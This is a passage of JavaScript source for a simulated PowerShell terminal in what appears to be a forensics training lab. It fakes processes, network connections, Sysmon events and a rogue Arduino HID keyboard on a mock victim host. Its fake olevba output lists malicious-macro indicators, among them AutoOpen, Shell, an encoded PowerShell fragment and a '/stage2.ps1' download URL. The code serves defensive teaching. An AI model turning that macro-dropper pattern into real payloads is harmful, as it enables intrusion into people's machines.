  const pnp = [{ Status: "OK", Class: "Keyboard", FriendlyName: "Standard PS/2 Keyboard", InstanceId: "ACPI\\PNP0303\\4&1A2B3C&0" }, { Status: "OK", Class: "Mouse", FriendlyName: "Logitech Unifying Receiver (whitelist)", InstanceId: "HID\\VID_046D&PID_C52B\\7&2C1D&0&0000" }];
  if (vic) pnp.splice(1, 0, { Status: "OK", Class: "Keyboard", FriendlyName: "HID Keyboard Device (Arduino LLC)", InstanceId: "HID\\" + D.VID + "\\7&1A2B3C&0&0000" });
  return { cwd: home, env: { computername: m.name, username: user, userprofile: home, temp: home + "\\AppData\\Local\\Temp", userdomain: "SLN", os: "Windows_NT" }, vars: {}, fsx: mkFs(files), procs, conns, dns, pnp, hist: [], vic, user, home,
    psv: { __ht: 1, PSVersion: "5.1.22621.4391", PSEdition: "Desktop", BuildVersion: "10.0.22621.4391", CLRVersion: "4.0.30319.42000" } };
}
const V = (h) => h; /* view helper */
const PROC_VIEW = [["Handles", o => o.Handles, "r"], ["NPM(K)", o => o.NPM, "r"], ["PM(K)", o => o.PM, "r"], ["WS(K)", o => o.WS, "r"], ["CPU(s)", o => o.CPU == null ? "" : o.CPU.toFixed(2), "r"], ["Id", o => o.Id, "r"], ["SI", o => o.SI, "r"], ["ProcessName", o => o.ProcessName, "l"]];

/* ---------- cmdlets ---------- */
const CMD = {};
const CASE = { childitem: "ChildItem", filehash: "FileHash", ciminstance: "CimInstance", nettcpconnection: "NetTCPConnection", dnsclientcache: "DnsClientCache", pnpdevice: "PnpDevice", winevent: "WinEvent", localuser: "LocalUser", dnsname: "DnsName", netconnection: "NetConnection", webrequest: "WebRequest", psdrive: "PSDrive", pssession: "PSSession", "foreach": "ForEach", convertto: "ConvertTo" };
const def = (name, o) => { o.name = name.split("-").map(p => CASE[p] || (p[0].toUpperCase() + p.slice(1))).join("-"); CMD[name] = o; };
const needS = cx => cx.s;
const inpOrPos = (a, input) => input.length ? input : asArr(a.pos[0]);

def("write-output", { syn: "Sends the specified objects to the next command in the pipeline.", p: [], h: (a) => a.pos.flatMap(asArr) });
def("write-host", { syn: "Writes customized output to a host.", p: ["ForegroundColor", "BackgroundColor", "Object", "Separator"], sw: ["NoNewline"], h: (a, inp, sc, cx) => { cx.out.push(a.pos.map(toStr).join(" ")); } });
def("clear-host", { syn: "Clears the display in the host program.", h: (a, i, sc, cx) => { cx.clear(); return []; } });
def("out-null", { syn: "Hides the output instead of sending it down the pipeline.", h: () => [] });
def("out-string", { syn: "Sends objects to the host as a series of strings.", sw: ["Stream"], h: (a, inp, sc, cx) => [formatOut(inp, cx)] });
def("get-location", { syn: "Gets information about the current working location.", h: (a, i, sc, cx) => ({ Path: cx.s.cwd }) });
def("set-location", { syn: "Sets the current working location to a specified location.", p: ["Path", "LiteralPath"], h: (a, i, sc, cx) => { const s = cx.s, t = toStr(a.n.Path != null ? a.n.Path : a.pos[0] != null ? a.pos[0] : s.home), p = winPath(s.cwd, t, s.env), e = s.fsx.get(p) || (/^[a-z]:\\?$/i.test(p) ? { d: 1, path: p } : null); if (!e) throw pathNF(p, "SetLocation"); if (!e.d) throw new PSError("Cannot set location: '" + p + "' is not a directory.", "InvalidArgument", "PathIsNotDirectory", p); s.cwd = /^[a-z]:$/i.test(e.path) ? e.path + "\\" : e.path; return []; } });
def("test-path", { syn: "Determines whether all elements of a path exist.", p: ["Path", "LiteralPath", "PathType"], h: (a, i, sc, cx) => { const s = cx.s, p = winPath(s.cwd, a.n.Path != null ? a.n.Path : a.pos[0], s.env); return !!(s.fsx.get(p) || /^[a-z]:\\?$/i.test(p)); } });
function listPath(a, cx, recurse) {
  const s = cx.s; const raw = toStr(a.n.Path != null ? a.n.Path : a.pos[0] != null ? a.pos[0] : "."); const p0 = winPath(s.cwd, raw.replace(/[*?][^\\]*$/, "") || ".", s.env);
  const hasW = /[*?]/.test(raw), pat = hasW ? wild(raw.split(/[\\/]/).pop()) : (a.n.Filter ? wild(a.n.Filter) : null);
  const base = hasW ? p0 : winPath(s.cwd, raw, s.env), e = s.fsx.get(base);
  if (!e && !/^[a-z]:\\?$/i.test(base)) throw pathNF(base, "GetChildItem");
  const walk = d => { let r = []; s.fsx.kids(d).forEach(k => { r.push(k); if (recurse && k.d) r = r.concat(walk(k.path)); }); return r; };
  if (e && !e.d) return [e]; let list = walk(base);
  if (a.n.File) list = list.filter(x => !x.d); if (a.n.Directory) list = list.filter(x => x.d); if (pat) list = list.filter(x => pat.test(x.name));
  if (!a.n.Force) list = list.filter(x => x.name !== "AppData" || recurse); return list;
}
def("get-childitem", { syn: "Gets the items and child items in one or more specified locations.", p: ["Path", "LiteralPath", "Filter", "Include", "Exclude", "Depth"], sw: ["Recurse", "Force", "Name", "File", "Directory"], h: (a, i, sc, cx) => { const l = listPath(a, cx, a.n.Recurse); if (a.n.Name) return l.map(x => x.name); return l.map(x => fsObj(x)); } });
def("get-item", { syn: "Gets the item at the specified location.", p: ["Path", "LiteralPath"], sw: ["Force"], h: (a, i, sc, cx) => { const s = cx.s, p = winPath(s.cwd, a.n.Path != null ? a.n.Path : a.pos[0], s.env), e = s.fsx.get(p); if (!e) throw pathNF(p, "GetItem"); return fsObj(e); } });
def("get-content", { syn: "Gets the content of the item at the specified location.", p: ["Path", "LiteralPath", "TotalCount", "Head", "Tail", "Raw"], sw: ["Raw"], h: (a, i, sc, cx) => { if (a.n.Path == null && a.pos[0] == null) throw new PSError("Cannot process command because of one or more missing mandatory parameters: Path.", "InvalidArgument", "MissingMandatoryParameter,Microsoft.PowerShell.Commands.GetContentCommand"); const s = cx.s, p = winPath(s.cwd, a.n.Path != null ? a.n.Path : a.pos[0], s.env), e = s.fsx.get(p); if (!e) throw pathNF(p, "GetContent"); if (e.d) throw new PSError("Access to the path '" + p + "' is denied.", "PermissionDenied", "GetContentReaderUnauthorizedAccessError,Microsoft.PowerShell.Commands.GetContentCommand", p);
  let lines = e.t.split("\n"); const n = a.n.TotalCount || a.n.Head; if (n) lines = lines.slice(0, +n); if (a.n.Tail) lines = lines.slice(-a.n.Tail); return a.n.Raw ? [lines.join("\n")] : lines; } });
def("get-filehash", { syn: "Computes the hash value for a file by using a specified hash algorithm.", p: ["Path", "LiteralPath", "Algorithm"], h: (a, i, sc, cx) => { const s = cx.s, p = winPath(s.cwd, a.n.Path != null ? a.n.Path : a.pos[0], s.env), e = s.fsx.get(p); if (!e || e.d) throw pathNF(p, "GetFileHash");
  return { Algorithm: toStr(a.n.Algorithm || "SHA256").toUpperCase(), Hash: (e.hash || fakeHash(e.t + e.path)).toUpperCase(), Path: e.path }; } });
def("remove-item", { syn: "Deletes the specified items.", p: ["Path", "LiteralPath"], sw: ["Recurse", "Force"], h: (a, i, sc, cx) => { const s = cx.s, p = winPath(s.cwd, a.n.Path != null ? a.n.Path : a.pos[0], s.env), e = s.fsx.get(p); if (!e) throw pathNF(p, "RemoveItem"); s.fsx.del(p); L().audit("Remove-Item " + p); return []; } });
def("get-process", { syn: "Gets the processes that are running on the local computer.", p: ["Name", "Id", "ComputerName"], h: (a, i, sc, cx) => { const s = cx.s; let l = s.procs.map(p => Object.assign({ __view: PROC_VIEW }, p));
  const nm = a.n.Name != null ? a.n.Name : (typeof a.pos[0] === "string" ? a.pos[0] : null), id = a.n.Id != null ? a.n.Id : (typeof a.pos[0] === "number" ? a.pos[0] : null);
  if (nm != null) { const w = asArr(nm).map(x => wild(x)); l = l.filter(p => w.some(r => r.test(p.ProcessName))); if (!l.length) throw new PSError("Cannot find a process with the name \"" + nm + "\". Verify the process name and call the cmdlet again.", "ObjectNotFound", "NoProcessFoundForGivenName,Microsoft.PowerShell.Commands.GetProcessCommand", nm); }
  if (id != null) { l = l.filter(p => asArr(id).map(Number).includes(p.Id)); if (!l.length) throw new PSError("Cannot find a process with the process identifier " + id + ".", "ObjectNotFound", "NoProcessFoundForGivenId,Microsoft.PowerShell.Commands.GetProcessCommand", id); }
  return l; } });
def("stop-process", { syn: "Stops one or more running processes.", p: ["Name", "Id", "InputObject"], sw: ["Force", "PassThru"], h: (a, inp, sc, cx) => { const s = cx.s; let ids = a.n.Id != null ? asArr(a.n.Id).map(Number) : typeof a.pos[0] === "number" ? [a.pos[0]] : inp.map(o => o.Id);
  if (a.n.Name != null || typeof a.pos[0] === "string") { const w = wild(a.n.Name || a.pos[0]); ids = s.procs.filter(p => w.test(p.ProcessName)).map(p => p.Id); if (!ids.length) throw new PSError("Cannot find a process with the name \"" + (a.n.Name || a.pos[0]) + "\". Verify the process name and call the cmdlet again.", "ObjectNotFound", "NoProcessFoundForGivenName,Microsoft.PowerShell.Commands.StopProcessCommand"); }
  ids.forEach(id => { if (id === 4 || id === 780) throw new PSError("Cannot stop process \"" + (s.procs.find(p => p.Id === id) || {}).ProcessName + " (" + id + ")\" because of the following error: Access is denied", "CloseError", "CouldNotStopProcess,Microsoft.PowerShell.Commands.StopProcessCommand", id);
    const p = s.procs.find(x => x.Id === id); if (!p) throw new PSError("Cannot find a process with the process identifier " + id + ".", "ObjectNotFound", "NoProcessFoundForGivenId,Microsoft.PowerShell.Commands.StopProcessCommand", id);
    s.procs = s.procs.filter(x => x.Id !== id); s.conns = s.conns.filter(c => c.OwningProcess !== id); L().audit("Stop-Process " + p.ProcessName + " (" + id + ")"); }); return []; } });
def("get-ciminstance", { syn: "Gets instances of CIM classes.", p: ["ClassName", "Class", "Filter"], h: (a, i, sc, cx) => { const cls = lc(toStr(a.n.ClassName || a.n.Class || a.pos[0] || "")), s = cx.s;
  if (cls === "win32_process") { return s.procs.map(p => ({ __view: [["ProcessId", o => o.ProcessId, "r"], ["Name", o => o.Name, "l"], ["HandleCount", o => o.HandleCount, "r"], ["WorkingSetSize", o => o.WorkingSetSize, "r"], ["VirtualSize", o => o.VirtualSize, "r"]], ProcessId: p.Id, Name: p.ProcessName + ".exe", HandleCount: p.Handles, WorkingSetSize: p.WS * 1024, VirtualSize: p.WS * 4096, CommandLine: p.CommandLine, ExecutablePath: p.Path, ParentProcessId: p.ParentProcessId })); }
  if (cls === "win32_operatingsystem") return { Caption: "Microsoft Windows 11 Pro", Version: "10.0.22621", CSName: s.env.computername, LastBootUpTime: "23/11/2026 08:02:11" };
  if (cls === "win32_computersystem") return { Name: s.env.computername, Domain: "sln.local", Manufacturer: "Dell Inc.", Model: "Latitude 5440" };
  throw new PSError("Invalid class \"" + (a.n.ClassName || a.pos[0]) + "\"", "MetadataError", "HRESULT 0x80041010,Microsoft.Management.Infrastructure.CimCmdlets.GetCimInstanceCommand"); } });
def("get-service", { syn: "Gets the services on the computer.", p: ["Name", "DisplayName"], h: (a) => { const l = [["Running", "EventLog", "Windows Event Log"], ["Running", "Sysmon64", "Sysmon64"], ["Running", "WazuhSvc", "Wazuh"], ["Running", "WinDefend", "Microsoft Defender Antivirus Service"], ["Stopped", "RemoteRegistry", "Remote Registry"], ["Running", "Dnscache", "DNS Client"]].map(x => ({ Status: x[0], Name: x[1], DisplayName: x[2] }));
  const n = a.n.Name || a.pos[0]; return n ? l.filter(x => wild(n).test(x.Name)) : l; } });
def("get-nettcpconnection", { syn: "Gets TCP connections.", p: ["State", "RemoteAddress", "OwningProcess", "LocalPort", "RemotePort"], h: (a, i, sc, cx) => { const s = cx.s; let l = s.conns.map(c => Object.assign({ __view: [["LocalAddress", o => o.LocalAddress, "l"], ["LocalPort", o => o.LocalPort, "r"], ["RemoteAddress", o => o.RemoteAddress, "l"], ["RemotePort", o => o.RemotePort, "r"], ["State", o => o.State, "l"], ["OwningProcess", o => o.OwningProcess, "r"]] }, c));
  ["State", "RemoteAddress", "OwningProcess", "LocalPort", "RemotePort"].forEach(k => { if (a.n[k] != null) l = l.filter(c => lc(toStr(c[k])) === lc(toStr(a.n[k]))); }); return l; } });
def("get-dnsclientcache", { syn: "Gets the contents of the DNS client cache.", p: ["Name", "Entry"], h: (a, i, sc, cx) => { const s = cx.s; return s.dns.map(d => Object.assign({ __view: [["Entry", o => o.Entry, "l"], ["RecordName", o => o.Name, "l"], ["RecordType", o => o.Type, "l"], ["Status", () => "0", "l"], ["Section", () => "1", "l"], ["TimeToLive", o => o.TimeToLive, "r"], ["Data", o => o.Data, "l"]] }, d)); } });
def("get-pnpdevice", { syn: "Returns information about Plug and Play (PnP) devices.", p: ["Class", "FriendlyName", "PresentOnly"], sw: ["PresentOnly"], h: (a, i, sc, cx) => { const s = cx.s; let l = s.pnp.concat(!s.vic && L().localPnp ? L().localPnp() : []).map(d => Object.assign({ __view: [["Status", o => o.Status, "l"], ["Class", o => o.Class, "l"], ["FriendlyName", o => o.FriendlyName, "l"], ["InstanceId", o => o.InstanceId, "l"]] }, d)); if (a.n.Class) l = l.filter(d => lc(d.Class) === lc(a.n.Class)); if (a.n.FriendlyName) l = l.filter(d => wild(a.n.FriendlyName).test(d.FriendlyName));
  return l; } });
def("get-winevent", { syn: "Gets events from event logs and event tracing log files on local and remote computers.", p: ["LogName", "MaxEvents", "FilterHashtable", "ProviderName"], sw: ["Oldest"], h: (a, i, sc, cx) => { const s = cx.s; if (!s.vic) return [];
  const fh = a.n.FilterHashtable || {}, ln = lc(toStr(a.n.LogName || fh.LogName || a.pos[0] || "")), id = fh.Id != null ? asArr(fh.Id).map(Number) : null, D = L();
  if (!ln) throw new PSError("Cannot validate argument: -LogName atau -FilterHashtable wajib diisi.", "InvalidArgument", "ParameterArgumentValidationError");
  let ev = D.EVENTS.filter(e => ln.includes("sysmon") ? e[2] === "Sysmon" : ln === "security" ? e[2] === "Security" : ln === "system" ? e[2] === "Kernel-PnP" : false);
  if (id) ev = ev.filter(e => id.includes(+e[1])); ev = ev.slice().reverse(); if (a.n.MaxEvents) ev = ev.slice(0, +a.n.MaxEvents);
  if (!ev.length && !ln.match(/sysmon|security|system/)) throw new PSError("There is not an event log on the localhost computer that matches \"" + (a.n.LogName || fh.LogName) + "\".", "ObjectNotFound", "NoMatchingLogsFound,Microsoft.PowerShell.Commands.GetWinEventCommand");
  return ev.map(e => ({ __view: [["TimeCreated", o => o.TimeCreated, "l"], ["Id", o => o.Id, "r"], ["LevelDisplayName", o => o.LevelDisplayName, "l"], ["Message", o => o.Message, "l"]], TimeCreated: "23/11/2026 " + e[0] + " AM", Id: +e[1], LevelDisplayName: "Information", ProviderName: e[2], Message: e[3] })); } });
def("get-localuser", { syn: "Gets local user accounts.", h: (a, i, sc, cx) => [{ Name: "Administrator", Enabled: false, Description: "Built-in account for administering the computer" }, { Name: cx.s.user, Enabled: true, Description: "" }] });
def("get-date", { syn: "Gets the current date and time.", p: ["Format"], h: (a) => { const d = L().now(), l = new Date(d.getTime() + 7 * 3600000), days = ["Sunday", "Monday", "Tuesday", "Wednesday", "Thursday", "Friday", "Saturday"], mons = ["January", "February", "March", "April", "May", "June", "July", "August", "September", "October", "November", "December"];
  const H = l.getUTCHours(), f = a.n.Format; if (f) return toStr(f).replace(/yyyy/g, l.getUTCFullYear()).replace(/MM/g, pad2(l.getUTCMonth() + 1)).replace(/dd/g, pad2(l.getUTCDate())).replace(/HH/g, pad2(H)).replace(/mm/g, pad2(l.getUTCMinutes())).replace(/ss/g, pad2(l.getUTCSeconds()));
  return days[l.getUTCDay()] + ", " + mons[l.getUTCMonth()] + " " + l.getUTCDate() + ", " + l.getUTCFullYear() + " " + (H % 12 || 12) + ":" + pad2(l.getUTCMinutes()) + ":" + pad2(l.getUTCSeconds()) + " " + (H >= 12 ? "PM" : "AM"); } });
def("resolve-dnsname", { syn: "Performs a DNS name query resolution for the specified name.", p: ["Name", "Type"], h: (a) => { const n = lc(toStr(a.n.Name || a.pos[0] || "").replace(/[\[\]]/g, "")), D = L(); if (n === D.DOM) return { __view: [["Name", o => o.Name, "l"], ["Type", o => o.Type, "l"], ["TTL", o => o.TTL, "r"], ["Section", o => o.Section, "l"], ["IPAddress", o => o.IPAddress, "l"]], Name: n, Type: "A", TTL: 300, Section: "Answer", IPAddress: D.IP };
  if (n.endsWith("samudra-logistik.example")) return { __view: [["Name", o => o.Name, "l"], ["Type", o => o.Type, "l"], ["TTL", o => o.TTL, "r"], ["Section", o => o.Section, "l"], ["IPAddress", o => o.IPAddress, "l"]], Name: n, Type: "A", TTL: 300, Section: "Answer", IPAddress: "10.20.1.5" };
  throw new PSError(n + " : DNS name does not exist", "ResourceUnavailable", "DNS_ERROR_RCODE_NAME_ERROR,Microsoft.DnsClient.Commands.ResolveDnsName", n); } });
def("test-netconnection", { syn: "Displays diagnostic information for a connection.", p: ["ComputerName", "Port", "CommonTCPPort"], h: (a) => { const c = toStr(a.n.ComputerName || a.pos[0] || ""), port = a.n.Port, ext = c === L().IP || c === L().DOM; return { ComputerName: c, RemoteAddress: ext ? L().IP : "10.20.1.5", RemotePort: port || "", InterfaceAlias: "Ethernet0", SourceAddress: "10.20.1.15", TcpTestSucceeded: !ext }; } });
def("invoke-webrequest", { syn: "Gets content from a web page on the Internet.", p: ["Uri", "OutFile", "Method"], sw: ["UseBasicParsing"], h: (a) => { const u = toStr(a.n.Uri || a.pos[0] || ""); throw new PSError("Unable to connect to the remote server", "InvalidOperation", "WebCmdletWebResponseException,Microsoft.PowerShell.Commands.InvokeWebRequestCommand", u); } });
def("get-history", { syn: "Gets a list of the commands entered during the current session.", h: (a, i, sc, cx) => cx.sess.local.hist.map((c, k) => ({ Id: k + 1, CommandLine: c, __view: [["Id", o => o.Id, "r"], ["CommandLine", o => o.CommandLine, "l"]] })) });
def("get-alias", { syn: "Gets the aliases for the current session.", p: ["Name"], h: (a) => { const n = a.n.Name || a.pos[0]; return Object.keys(ALIAS).filter(k => !n || wild(n).test(k)).map(k => ({ CommandType: "Alias", Name: k + " -> " + CMD[ALIAS[k]]?.name || ALIAS[k], Version: "", Source: "" })).map(o => ({ __view: [["CommandType", x => x.CommandType, "l"], ["Name", x => x.Name, "l"]], CommandType: o.CommandType, Name: o.Name })); } });
def("get-command", { syn: "Gets all commands.", p: ["Name"], h: (a) => { const n = a.n.Name || a.pos[0]; return Object.keys(CMD).filter(k => !n || wild(n).test(k)).map(k => ({ __view: [["CommandType", o => o.CommandType, "l"], ["Name", o => o.Name, "l"], ["Version", o => o.Version, "l"], ["Source", o => o.Source, "l"]], CommandType: "Cmdlet", Name: CMD[k].name, Version: "3.1.0.0", Source: "Microsoft.PowerShell.Management" })); } });
def("get-help", { syn: "Displays information about Windows PowerShell commands and concepts.", p: ["Name"], h: (a) => { let n = lc(toStr(a.n.Name || a.pos[0] || "")); n = ALIAS[n] || n; if (!n) return "TOPIC\n    Windows PowerShell Help System (lab)\n\nLONG DESCRIPTION\n    Gunakan: Get-Help <cmdlet>   atau   Get-Command   untuk melihat daftar."; const d = CMD[n]; if (!d) throw new PSError("Get-Help could not find " + n + " in a help file in this session.", "ObjectNotFound", "HelpNotFound,Microsoft.PowerShell.Commands.GetHelpCommand");
  return "\nNAME\n    " + d.name + "\n\nSYNOPSIS\n    " + (d.syn || "") + "\n\nSYNTAX\n    " + d.name + " " + (d.p || []).map(x => "[-" + x + " <Object>]").concat((d.sw || []).map(x => "[-" + x + "]")).join(" ") + " [<CommonParameters>]\n"; } });
def("get-psdrive", { syn: "Gets drives in the current session.", h: () => [{ Name: "C", Used: "182.4", Free: "64.1", Provider: "FileSystem", Root: "C:\\" }] });

/* pipeline utils */
const scr = (a, sc, cx, item, src) => runStatements(src, { vars: sc.vars, _: item }, cx);
def("where-object", { syn: "Selects objects from a collection based on their property values.", rawArgs: true, h: (a, inp, sc, cx) => { const t = a.raw; if (!t.length) throw new PSError("Cmdlet Where-Object at command pipeline position 2 requires a script block or property.", "InvalidArgument", "MissingArgument");
  if (t[0][0] === "{") { const src = t[0].slice(1, -1); return inp.filter(x => truthy(unwrap(scr(a, sc, cx, x, src)))); }
  const prop = t[0], op = lc((t[1] || "").replace(/^-/, "")), rv = t[2] != null ? (/^["']/.test(t[2]) ? strLit(t[2], sc, cx) : isExprStart(t[2]) ? evalExpr(t[2], sc, cx) : t[2]) : null;
  return inp.filter(x => op ? truthy(compare(op, getMember(x, prop), rv)) : truthy(getMember(x, prop))); } });
def("foreach-object", { syn: "Performs an operation against each item in a collection of input objects.", rawArgs: true, h: (a, inp, sc, cx) => { const t = a.raw; if (!t.length) throw new PSError("Cmdlet ForEach-Object requires a script block.", "InvalidArgument", "MissingArgument");
  if (t[0][0] === "{") { const src = t[0].slice(1, -1); return inp.flatMap(x => scr(a, sc, cx, x, src)); } const mn = t[0].replace(/^-MemberName$/i, "") || t[1]; return inp.map(x => getMember(x, t[0].startsWith("-") ? t[1] : t[0])); } });
def("sort-object", { syn: "Sorts objects by property values.", p: ["Property"], sw: ["Descending", "Unique"], h: (a, inp) => { const pr = a.n.Property != null ? asArr(a.n.Property) : asArr(a.pos[0]); const key = x => pr.length ? toStr(pr[0]) : null; const k = key();
  const l = inp.slice().sort((x, y) => { const vx = k ? getMember(x, k) : x, vy = k ? getMember(y, k) : y; const c = (typeof vx === "number" && typeof vy === "number") ? vx - vy : toStr(vx).localeCompare(toStr(vy), undefined, { sensitivity: "base", numeric: true }); return a.n.Descending ? -c : c; }); return l; } });
def("measure-object", { syn: "Calculates the numeric properties of objects, and the characters, words, and lines in string objects.", p: ["Property"], sw: ["Sum", "Average", "Maximum", "Minimum", "Line", "Word", "Character"], h: (a, inp) => { const pr = a.n.Property || a.pos[0], r = { Count: inp.length, Average: null, Sum: null, Maximum: null, Minimum: null, Property: pr || null }; if (pr) { const v = inp.map(x => +getMember(x, pr)).filter(x => !isNaN(x)); if (a.n.Sum) r.Sum = v.reduce((s, x) => s + x, 0); if (a.n.Average) r.Average = v.reduce((s, x) => s + x, 0) / (v.length || 1); if (a.n.Maximum) r.Maximum = Math.max(...v); if (a.n.Minimum) r.Minimum = Math.min(...v); } return r; } });
def("group-object", { syn: "Groups objects that contain the same value for specified properties.", p: ["Property"], h: (a, inp) => { const pr = a.n.Property || a.pos[0], g = {}, order = []; inp.forEach(x => { const k = pr ? toStr(getMember(x, pr)) : toStr(x); if (!g[k]) { g[k] = []; order.push(k); } g[k].push(x); }); return order.map(k => ({ Count: g[k].length, Name: k, Group: g[k] })); } });
def("select-object", { syn: "Selects objects or object properties.", p: ["Property", "ExpandProperty", "First", "Last", "Skip"], sw: ["Unique"], h: (a, inp, sc, cx) => { let l = inp.slice(); if (a.n.Skip) l = l.slice(+a.n.Skip); if (a.n.First != null) l = l.slice(0, +a.n.First); if (a.n.Last != null) l = l.slice(-a.n.Last);
  if (a.n.ExpandProperty) return l.flatMap(x => asArr(getMember(x, a.n.ExpandProperty)));
  const props = a.n.Property != null ? asArr(a.n.Property) : a.pos.length ? asArr(a.pos[0]) : null; if (!props) return a.n.Unique ? [...new Map(l.map(x => [toStr(x), x])).values()] : l;
  const out = l.map(x => { const o = {}; props.forEach(p => { if (isObj(p)) { const nm = p.Name || p.N || p.Label || p.L, ex = p.Expression || p.E; o[nm] = ex && ex.__sb != null ? unwrap(scr(a, sc, cx, x, ex.__sb)) : getMember(x, ex); } else if (p === "*") visKeys(x).forEach(k => { o[k] = x[k]; }); else if (/[*?]/.test(p)) visKeys(x).filter(k => wild(p).test(k)).forEach(k => { o[k] = x[k]; }); else o[(visKeys(x).find(k => lc(k) === lc(p)) || p)] = getMember(x, p); }); return o; });
  return a.n.Unique ? [...new Map(out.map(x => [toStr(x), x])).values()] : out; } });
function fmtProps(a, sc, cx) { const pr = a.n.Property != null ? asArr(a.n.Property) : a.pos.length ? asArr(a.pos[0]) : null; if (!pr) return null; return pr.map(p => isObj(p) ? { name: p.Name || p.N || p.Label || p.L, fn: x => { const ex = p.Expression || p.E; return ex.__sb != null ? unwrap(scr(a, sc, cx, x, ex.__sb)) : getMember(x, ex); } } : { name: toStr(p), key: p, fn: x => getMember(x, p) }); }
def("format-table", { syn: "Formats the output as a table.", p: ["Property"], sw: ["AutoSize", "Wrap", "HideTableHeaders"], h: (a, inp, sc, cx) => { if (!inp.length) return []; let pr = fmtProps(a, sc, cx); if (pr && pr.some(p => p.name === "*")) pr = visKeys(inp[0]).map(k => ({ name: k, fn: x => x[k] })); return { __out: fmtTable(inp.filter(isObj), cx, pr) }; } });
def("format-list", { syn: "Formats the output as a list of properties in which each property appears on a new line.", p: ["Property"], h: (a, inp, sc, cx) => { if (!inp.length) return []; let pr = fmtProps(a, sc, cx); if (pr && pr.some(p => p.name === "*")) pr = null; const objs = inp.filter(isObj); if (!pr && objs[0] && objs[0].__view) { return { __out: fmtList(objs, cx, objs[0].__view.map(v => ({ name: v[0], fn: o => typeof v[1] === "function" ? v[1](o) : o[v[1]] })).concat(visKeys(objs[0]).filter(k => !objs[0].__view.some(v => v[0] === k)).map(k => ({ name: k, fn: o => o[k] })))) }; } return { __out: fmtList(objs, cx, pr) }; } });
def("convertto-json", { syn: "Converts an object to a JSON-formatted string.", p: ["Depth"], sw: ["Compress"], h: (a, inp) => { const clean = o => Array.isArray(o) ? o.map(clean) : isObj(o) ? Object.fromEntries(Object.keys(o).filter(k => k[0] !== "_" && k !== "__view").map(k => [k, clean(o[k])])) : o; return JSON.stringify(clean(inp.length === 1 ? inp[0] : inp), null, a.n.Compress ? 0 : 4); } });
def("select-string", { syn: "Finds text in strings and files.", p: ["Pattern", "Path", "LiteralPath"], sw: ["SimpleMatch", "CaseSensitive", "NotMatch"], h: (a, inp, sc, cx) => { const pat = a.n.Pattern != null ? a.n.Pattern : a.pos[0], s = cx.s; if (pat == null) throw new PSError("Cannot bind argument to parameter 'Pattern' because it is null.", "InvalidData", "ParameterArgumentValidationError");
  const re = a.n.SimpleMatch ? new RegExp(toStr(pat).replace(/[.*+?^${}()|[\]\\]/g, "\\$&"), a.n.CaseSensitive ? "" : "i") : new RegExp(toStr(pat), a.n.CaseSensitive ? "" : "i"); let src = inp.map(x => ({ line: toStr(x), file: null }));
  const pth = a.n.Path != null ? a.n.Path : a.pos[1]; if (pth != null) { src = []; asArr(pth).forEach(pp => { const p = winPath(s.cwd, pp, s.env), e = s.fsx.get(p); if (!e) throw pathNF(p, "SelectString"); e.t.split("\n").forEach((l, i) => src.push({ line: l, file: e.path, n: i + 1 })); }); }
  return src.filter(x => re.test(x.line) !== !!a.n.NotMatch).map(x => x.file ? x.file + ":" + x.n + ":" + x.line : x.line); } });

/* ---------- native ---------- */
const NAT = {
  hostname: (a, i, cx) => cx.s.env.computername, ver: () => "Microsoft Windows [Version 10.0.22621.4391]", exit: (a, i, cx) => { if (cx.sess.remote) cx.sess.remote = null; else cx.exit(); return []; },
  olevba: (a, i, cx) => { const s = cx.s, f = a.filter(x => !x.startsWith("-"))[0]; if (!f) return "usage: olevba [options] <filename>"; const p = winPath(s.cwd, f, s.env), e = s.fsx.get(p); if (!e || e.d) return "olevba: ERROR " + f + ": No such file or directory"; if (!/\.docm$/i.test(e.name)) return "olevba: " + e.name + ": No VBA macros found."; const D = L();
    return ["olevba 0.60.1 on Python 3.12 - http://decalage.info/python/oletools", "===============================================================================", "FILE: " + p, "Type: OpenXML", "-------------------------------------------------------------------------------", "VBA MACRO ThisDocument.cls", "in file: word/vbaProject.bin - OLE stream: 'VBA/ThisDocument'", "- - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - ", D.DOCM_STRINGS.split("\n").slice(2).join("\n"),
      "+----------+--------------------+---------------------------------------------+", "|Type      |Keyword             |Description                                  |", "+----------+--------------------+---------------------------------------------+",
      "|AutoExec  |AutoOpen            |Runs when the Word document is opened        |", "|Suspicious|Shell               |May run an executable file or a system       |", "|Suspicious|WScript.Shell       |May run an executable file or a system       |", "|Suspicious|CreateObject        |May create an OLE object                     |", "|Suspicious|powershell          |May run PowerShell commands                  |", "|Suspicious|Hex/Base64 Strings  |-enc JABjAD0A... (encoded PowerShell)        |",
      "|IOC       |http://" + D.DOM + "/stage2.ps1|URL                |", "|IOC       |" + D.IP.padEnd(20) + "|IPv4 address                                 |", "+----------+--------------------+---------------------------------------------+"]; },
  whoami: (a, i, cx) => "sln\\" + cx.s.user, findstr: (a, inp) => { const p = a.filter(x => !x.startsWith("/"))[0] || ""; return inp.map(toStr).filter(l => lc(l).includes(lc(p))); },
  ipconfig: (a, i, cx) => ["", "Windows IP Configuration", "", "", "Ethernet adapter Ethernet0:", "", "   Connection-specific DNS Suffix  . : sln.local", "   IPv4 Address. . . . . . . . . . . : " + (cx.s.vic ? "10.20.4.31" : "10.20.1.15"), "   Subnet Mask . . . . . . . . . . . : 255.255.255.0", "   Default Gateway . . . . . . . . . : 10.20." + (cx.s.vic ? "4" : "1") + ".1", ""],
  netstat: (a, i, cx) => { const s = cx.s; return ["", "Active Connections", "", "  Proto  Local Address          Foreign Address        State           PID"].concat(s.conns.map(c => "  TCP    " + (c.LocalAddress + ":" + c.LocalPort).padEnd(21) + (c.RemoteAddress + ":" + c.RemotePort).padEnd(23) + (c.State === "Listen" ? "LISTENING" : "ESTABLISHED").padEnd(16) + c.OwningProcess)).concat([""]); },
  tasklist: (a, i, cx) => ["", "Image Name                     PID Session Name        Session#    Mem Usage", "========================= ======== ================ =========== ============"].concat(cx.s.procs.map(p => (p.ProcessName + ".exe").padEnd(25) + " " + String(p.Id).padStart(8) + " " + (p.SI ? "Console" : "Services").padEnd(16) + " " + String(p.SI).padStart(11) + " " + (p.WS.toLocaleString("en-US") + " K").padStart(12))),
  systeminfo: (a, i, cx) => ["Host Name:                 " + cx.s.env.computername, "OS Name:                   Microsoft Windows 11 Pro", "OS Version:                10.0.22621 N/A Build 22621", "System Boot Time:          23/11/2026, 08:02:11", "Domain:                    sln.local"],
